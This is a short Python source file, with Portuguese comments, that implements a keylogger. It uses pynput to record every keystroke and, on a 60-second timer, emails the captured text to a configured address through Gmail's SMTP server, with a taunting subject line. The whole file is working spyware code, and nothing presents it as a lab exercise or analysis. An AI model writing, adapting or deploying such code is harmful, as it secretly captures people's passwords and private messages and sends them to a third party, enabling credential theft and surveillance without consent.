from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#configuraçao de emails
EMAILORIGEM = ""
EMAILDESTINO = ""
SENHAEMAIL = ""

def sendEmail():
    global log
    if log:
        msg = MIMEText(log)
        msg ['SUBJECT'] = "got yo bitch ass"
        msg ['From'] = EMAILORIGEM
        msg ['To'] = EMAILDESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAILORIGEM, SENHAEMAIL)
            server.send_message(msg)
            server.quit
        except Exception as e:
            print("erro ao enviar")
            log = ""
     
    Timer(60, sendEmail).start()
    
def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "<"
        else:
            pass
with keyboard.Listener(on_press=on_press) as listener:
    sendEmail()
    listener.join()